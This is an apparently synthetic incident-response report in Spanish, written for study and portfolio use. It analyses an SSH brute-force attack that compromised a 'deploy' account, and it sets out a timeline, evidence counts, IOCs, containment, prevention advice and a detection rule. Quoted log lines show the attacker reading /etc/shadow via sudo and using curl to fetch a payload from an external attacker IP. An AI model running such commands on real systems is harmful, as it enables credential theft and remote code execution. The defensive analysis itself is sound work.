# Informe 01 — Investigación de fuerza bruta SSH con compromiso

## Resumen ejecutivo

El análisis de un log de autenticación SSH (`auth.log`, 377 líneas) de un servidor web identificó un ataque de fuerza bruta exitoso en la madrugada del 26/12. Una IP externa realizó 214 intentos de contraseña, comprometió la cuenta `deploy`, escaló privilegios vía `sudo`, leyó el archivo de hashes de contraseñas (`/etc/shadow`) y descargó un payload desde un servidor controlado por el atacante. La sesión maliciosa duró cerca de 15 minutos.

> Escenario sintético creado con fines de estudio y portafolio, basado en patrones reales de ataque observados en SOCs.

## Alcance y método

- **Fuente:** `auth.log` del servidor `servidor-web` (377 eventos, 26/12).
- **Herramientas:** terminal Linux — `grep`, `sort`, `uniq`, `head`.
- **Preguntas de la investigación:** ¿hubo ataque? ¿De dónde vino? ¿Logró entrar? ¿Qué hizo ahí dentro?

## Línea de tiempo

| Hora | Evento |
|---|---|
| 02:13:00 | Primera falla de contraseña (`backup`) desde `185.220.101.47` |
| 02:13–02:47 | 214 fallas de contraseña desde la misma IP, contra 10 usuarios |
| 02:47:12 | **Éxito:** `Accepted password for deploy` desde la IP atacante |
| 02:47:13 | Sesión abierta para `deploy` |
| 02:49:03 | `sudo /usr/bin/id` — reconocimiento de privilegios |
| 02:49:40 | `sudo /bin/cat /etc/shadow` — lectura de los hashes de contraseña |
| 02:51:17 | `curl http://185.220.101.47:8080/payload.sh` — descarga de payload |
| 03:02:55 | Desconexión del atacante |

## Evidencias

### 1. Fuerza bruta concentrada en una IP

Conteo de fallas de contraseña por IP de origen:

```
214 185.220.101.47
  5 192.168.1.15
  2 192.168.1.22
  1 192.168.1.30
```

Las IPs internas suman 8 fallas — patrón compatible con errores de escritura de usuarios legítimos. Las 214 fallas de la IP externa, en 34 minutos y de madrugada, caracterizan fuerza bruta automatizada.

### 2. Usuarios objetivo: diccionario de cuentas genéricas

```
30 postgres    21 backup     19 ftpuser
26 oracle      21 admin      18 deploy
22 user        19 test        2 rodolfo
22 ubuntu      19 root        2 maria.silva
                              1 agatha
```

El atacante probó cuentas de servicio y usuarios estándar (`postgres`, `oracle`, `ubuntu`, `root`, `admin`...), incluidas cuentas inexistentes (`Invalid user oracle`, `Invalid user test`). La cuenta comprometida, `deploy`, cayó tras solo 18 intentos — indicio de contraseña débil o predecible.

### 3. Compromiso y postexplotación

```
Dec 26 02:47:12 servidor-web sshd[2539]: Accepted password for deploy from 185.220.101.47 port 51234 ssh2
Dec 26 02:49:03 servidor-web sshd[2548]: deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/id
Dec 26 02:49:40 servidor-web sudo:   deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/cat /etc/shadow
Dec 26 02:51:17 servidor-web sudo:   deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/curl http://185.220.101.47:8080/payload.sh -o /tmp/payload.sh
Dec 26 03:02:55 servidor-web sshd[2210]: Disconnected from user deploy 185.220.101.47 port 51234
```

La cuenta `deploy` poseía privilegio de `sudo` sin restricción aparente, lo que permitió al atacante operar como root inmediatamente después del inicio de sesión.

### 4. Tráfico legítimo como línea base

Los demás inicios de sesión aceptados ocurrieron en horario laboral, con usuarios nombrados (`joao.santos`, `rodolfo`, `maria.silva`, `agatha`) desde IPs internas y una IP externa recurrente (`187.44.120.8`), compatible con teletrabajo/VPN. El contraste refuerza la anomalía de la sesión de las 02:47.

## Impacto

- **Credenciales de todos los usuarios expuestas:** con los hashes de `/etc/shadow`, el atacante puede romper contraseñas offline y volver como cualquier usuario, incluidos administradores.
- **Persistencia probable:** la descarga de `payload.sh` sugiere instalación de backdoor o malware; el servidor debe tratarse como totalmente comprometido.
- **Privilegio excesivo:** una cuenta de servicio (`deploy`) con `sudo` irrestricto convirtió una contraseña débil en acceso root.

## Indicadores de compromiso (IOC)

- IP atacante: `185.220.101.47`
- URL del payload: `http://185.220.101.47:8080/payload.sh`
- Cuenta comprometida: `deploy`
- Ventana del ataque: 26/12, 02:13–03:02

## Contención y respuesta recomendadas

1. Aislar el servidor de la red y preservar evidencias (imagen forense) antes de cualquier limpieza.
2. Bloquear la IP `185.220.101.47` en el firewall y buscar la misma IP en otros activos.
3. Desactivar la cuenta `deploy` y **forzar el cambio de contraseña de todos los usuarios** (los hashes se filtraron).
4. Tratar el host como comprometido: reconstruirlo desde una imagen limpia en lugar de solo eliminar el payload.
5. Revisar las cuentas con `sudo`, aplicando privilegio mínimo.

## Prevención

- Autenticación SSH solo por clave, con contraseña deshabilitada; MFA cuando sea posible.
- Fail2ban o equivalente: bloqueo automático tras pocas fallas.
- Contraseñas fuertes y únicas para cuentas de servicio; idealmente, sin inicio de sesión interactivo.
- Restringir SSH por VPN o lista de IPs permitidas; cambiar el puerto estándar reduce el ruido, pero no sustituye los puntos anteriores.
- Alerta en tiempo real para: muchas fallas por IP, inicio de sesión fuera del horario laboral y lectura de `/etc/shadow`.

## Regla de detección sugerida

Alertar cuando una misma IP externa genere **≥ 10 fallas de contraseña en 5 minutos** o cuando haya **inicio de sesión aceptado tras ≥ 5 fallas** desde la misma IP — el segundo criterio habría detectado este compromiso en el minuto en que ocurrió.

## Aprendizajes

- La fuerza bruta se reconoce por el conjunto: volumen, horario, IP externa y usuarios genéricos/inexistentes.
- "Accepted" después de muchas fallas es el evento más importante del log — es la frontera entre intento e invasión.
- La postexplotación deja rastros propios (`sudo`, comandos inusuales, descarga externa) que cuentan el impacto real.
- La línea base del tráfico legítimo es lo que permite separar ruido de ataque.
